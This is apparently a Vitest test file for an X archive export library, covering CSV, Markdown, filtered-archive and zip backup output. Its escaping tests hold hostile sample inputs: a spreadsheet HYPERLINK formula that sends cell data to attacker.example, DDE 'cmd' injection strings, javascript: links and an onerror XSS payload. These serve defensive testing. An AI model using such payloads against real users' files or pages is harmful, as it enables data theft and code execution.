import { strFromU8, unzipSync } from "fflate";
import { describe, expect, it } from "vitest";
import { exportCsv, exportMarkdown, markdownText, utf8Encode, type Post } from "@erase/core";
import { parseArchive, parseYtd } from "../../src/archive.ts";
import { buildSelection, exportBackup, exportFilteredArchive, selectionToJson } from "../../src/export.ts";
import { postUrl } from "../../src/ids.ts";
import { basicArchiveFiles, readBasicFixture } from "../testing.ts";

const xUrl = (username: string) => (post: Pick<Post, "id">) => postUrl(username, post.id);

let nextId = 1;
function makePost(over: Partial<Post> = {}): Post {
  return {
    id: over.id ?? String(1000 + nextId++),
    created_at: "2023-01-01T00:00:00Z",
    kind: "post",
    text: "",
    clean_text: "",
    x_lang: "en",
    lang_class: "latin",
    reply_to_id: null,
    reply_to_handle: null,
    repost_of_handle: null,
    likes: 0,
    reposts: 0,
    urls: [],
    mentions: [],
    hashtags: [],
    has_media: false,
    ...over,
  };
}

const archive = parseArchive(basicArchiveFiles());
const selected = ["999", "1600000000000000006", "1600000000000000002", "1600000000000000005"];

describe("exportFilteredArchive", () => {
  it("is byte-identical to Python json.dumps(indent=2, ensure_ascii=False)", () => {
    // expected-filtered.js was written by Python's json module from the same fixture files.
    const expected = readBasicFixture("expected-filtered.js");
    const out = utf8Encode(exportFilteredArchive(archive, selected));
    expect(Buffer.from(out).equals(expected)).toBe(true);
  });

  it("keeps original file order, untouched wrappers and unescaped Arabic", () => {
    const out = exportFilteredArchive(archive, new Set(selected));
    expect(out.startsWith("window.YTD.tweets.part0 = [\n  {\n    \"tweet\": {")).toBe(true);
    expect(out).toContain("الحمدُ للهِ");
    const wrappers = parseYtd(out) as Array<{ tweet: { id_str: string; edit_info?: unknown } }>;
    expect(wrappers.map((w) => w.tweet.id_str)).toEqual([
      "1600000000000000002",
      "1600000000000000005",
      "1600000000000000006",
      "999",
    ]);
    expect(wrappers[0]!.tweet.edit_info).toBeDefined();
    expect(parseArchive({ "data/tweets.js": out }).posts.map((p) => p.id).sort()).toEqual([...selected].sort());
  });

  it("handles an empty selection", () => {
    expect(exportFilteredArchive(archive, [])).toBe("window.YTD.tweets.part0 = []");
  });
});

describe("buildSelection", () => {
  it("lists items in original file order with account info", () => {
    const sel = buildSelection(archive, selected, new Date("2026-12-13T10:00:00.123Z"));
    expect(sel).toEqual({
      version: 1,
      account_id: "42",
      username: "me_user",
      generated_at: "2026-12-13T10:00:00Z",
      items: [
        { id: "1600000000000000002", kind: "post", repost_of_handle: null },
        { id: "1600000000000000005", kind: "post", repost_of_handle: null },
        { id: "1600000000000000006", kind: "repost", repost_of_handle: "rustlang" },
        { id: "999", kind: "post", repost_of_handle: null },
      ],
    });
    expect(JSON.parse(selectionToJson(sel))).toEqual(sel);
  });
});

describe("exportCsv", () => {
  const posts = [
    makePost({ id: "1", created_at: "2023-01-01T00:00:00Z", text: "hello, \"world\"" }),
    makePost({ id: "2", created_at: "2023-01-02T00:00:00Z", kind: "reply", text: "@friend مرحبا\nسطر" }),
    makePost({ id: "3", created_at: "2023-01-03T00:00:00Z", text: "=SUM(A1)" }),
  ];

  it("writes BOM, header, CRLF and minimal quoting", () => {
    const csv = exportCsv(posts, { primary: [0, 1, -1], labels: ["rust · code", "قهوة"], itemUrl: xUrl("me_user"), deleteIds: ["2"] });
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    const lines = csv.slice(1).split("\r\n");
    expect(lines[0]).toBe("id,created_at,kind,primary_category,label,text,url,delete");
    expect(lines[1]).toBe('1,2023-01-01T00:00:00Z,post,0,rust · code,"hello, ""world""",https://x.com/me_user/status/1,false');
    expect(csv).toContain("2,2023-01-02T00:00:00Z,reply,1,قهوة,\"'@friend مرحبا\nسطر\",https://x.com/me_user/status/2,true\r\n");
    expect(csv).toContain("3,2023-01-03T00:00:00Z,post,-1,,'=SUM(A1),https://x.com/me_user/status/3,false\r\n");
  });

  it("can leave formulas unescaped", () => {
    const csv = exportCsv(posts.slice(2), { primary: [-1], itemUrl: xUrl("u"), escapeFormulas: false });
    expect(csv).toContain(",=SUM(A1),");
  });
});

describe("exportMarkdown", () => {
  it("joins self-reply threads, skips reposts and unescapes entities", () => {
    const md = exportMarkdown(archive.posts, {
      linkLabel: "View on X",
      ids: ["1600000000000000001", "1600000000000000008", "1600000000000000006", "999"],
      itemUrl: xUrl("me_user"),
      title: "Kept",
    });
    expect(md).toBe(
      [
        "# Kept",
        "",
        "## 2022-12-31",
        "",
        "\\<3 code \\> sleep \\&amp; coffee",
        "",
        "[View on X](https://x.com/me_user/status/999)",
        "",
        "---",
        "",
        "## 2023-01-02",
        "",
        "Shipping my first Rust crate today \\& loving it #rustlang https://t.co/AbC123",
        "",
        "@me\\_user part two: tests pass now",
        "",
        "[View on X](https://x.com/me_user/status/1600000000000000001)",
        "",
        "---",
        "",
      ].join("\n"),
    );
  });
});

describe("exportBackup", () => {
  it("produces a zip that parses back to the same posts, without email", () => {
    const zip = exportBackup(archive, { generatedAt: new Date("2026-12-13T00:00:00Z") });
    const files = unzipSync(zip);
    expect(Object.keys(files).sort()).toEqual(["data/account.js", "data/tweets.js", "erase-backup.json"]);
    const meta = JSON.parse(strFromU8(files["erase-backup.json"]!));
    expect(meta).toEqual({
      version: 1,
      generated_at: "2026-12-13T00:00:00Z",
      post_count: 10,
      source_files: ["data/tweets.js", "data/tweets-part1.js"],
    });
    expect(strFromU8(files["data/account.js"]!)).not.toContain("email");
    const back = parseArchive(zip);
    expect(back.posts).toEqual(archive.posts);
    expect(back.account).toEqual(archive.account);
  });

  it("can back up a subset", () => {
    const back = parseArchive(exportBackup(archive, { ids: ["999", "1000"] }));
    expect(back.posts.map((p) => p.id)).toEqual(["999", "1000"]);
  });
});

describe("CSV formulas (spec §8)", () => {
  const formulas = [
    '=HYPERLINK("https://attacker.example/?d="&A1,"click")',
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "+1+1",
    "-2+3",
    "  =1+1",
    "\u00a0=1+1",
    "\t=1+1",
    "\r=1+1",
    "=مرحبا",
    "@friend ana msh 3aref",
  ];
  const plain = ["الحمد لله على كل حال", "ana msh 3aref leh keda", "عندي meeting بكرة a=b", "1-0 للأهلي"];

  it("neutralizes every text cell whose first non-space character starts a formula", () => {
    const posts = [...formulas, ...plain].map((text, i) => makePost({ id: String(i + 1), text }));
    const csv = exportCsv(posts, { primary: posts.map(() => 0), labels: ["=cmd|' /C calc'!A0"], itemUrl: xUrl("me_user") });
    const rows = csv.slice(1).split("\r\n").slice(1, -1);
    for (const f of formulas) expect(csv).toContain(/[",\r\n]/.test(f) ? `"'${f.replace(/"/g, '""')}"` : `'${f}`);
    for (const t of plain) expect(rows.some((r) => r.includes(`,${t},`))).toBe(true);
    expect(rows.every((r) => r.includes(",'=cmd|' /C calc'!A0,"))).toBe(true);
  });

  it("writes no post link for an invalid username", () => {
    const csv = exportCsv([makePost({ id: "1", text: "hi" })], { primary: [0], itemUrl: xUrl("x/../../evil") });
    expect(csv).toContain(",hi,,false");
    expect(postUrl("me_user", "12")).toBe("https://x.com/me_user/status/12");
    expect(postUrl("me_user", "12) [x](javascript:alert(1)")).toBeNull();
    expect(postUrl("![x](https://a.example/p.gif)", "12")).toBeNull();
  });
});

describe("Markdown escaping (spec §8)", () => {
  it("shows post text as written in Arabic, Arabizi and mixed text", () => {
    expect(markdownText("Root ![x](https://attacker.example/px.gif) and [click](javascript:alert(1))")).toBe(
      "Root !\\[x\\](https://attacker.example/px.gif) and \\[click\\](javascript:alert(1))",
    );
    expect(markdownText("<img src=x onerror=alert(1)> كلام")).toBe("\\<img src=x onerror=alert(1)\\> كلام");
    expect(markdownText("# not a heading\n1. not a list\n    not code\n> quote\n---\n===")).toBe(
      "\\# not a heading\n1\\. not a list\nnot code\n\\> quote\n\\---\n\\===",
    );
    expect(markdownText("ana msh 3aref *leh* _keda_ `code` | t | ~~s~~ \\ &copy;")).toBe(
      "ana msh 3aref \\*leh\\* \\_keda\\_ \\`code\\` \\| t \\| \\~\\~s\\~\\~ \\\\ \\&copy;",
    );
    expect(markdownText("الحمد لله على كل حال mixed عربي")).toBe("الحمد لله على كل حال mixed عربي");
  });

  it("escapes the title and links only to valid posts on X", () => {
    const posts = [
      makePost({ id: "1", text: "[click](javascript:alert(1)) صباح الخير" }),
      makePost({ id: "2", kind: "reply", reply_to_id: "1", text: "ana kman <script>" }),
    ];
    const md = exportMarkdown(posts, { linkLabel: "View on X", title: "[Kept](javascript:x)", itemUrl: xUrl("me_user") });
    const lines = md.split("\n");
    expect(lines[0]).toBe("# \\[Kept\\](javascript:x)");
    expect(lines.filter((l) => l.startsWith("["))).toEqual(["[View on X](https://x.com/me_user/status/1)"]);
    expect(md).toContain("\\[click\\](javascript:alert(1)) صباح الخير");
    expect(md).toContain("ana kman \\<script\\>");
    const noLink = exportMarkdown(posts, { linkLabel: "View on X", itemUrl: xUrl("x)(javascript:alert(1)") });
    expect(noLink).not.toContain("View on X");
  });
});
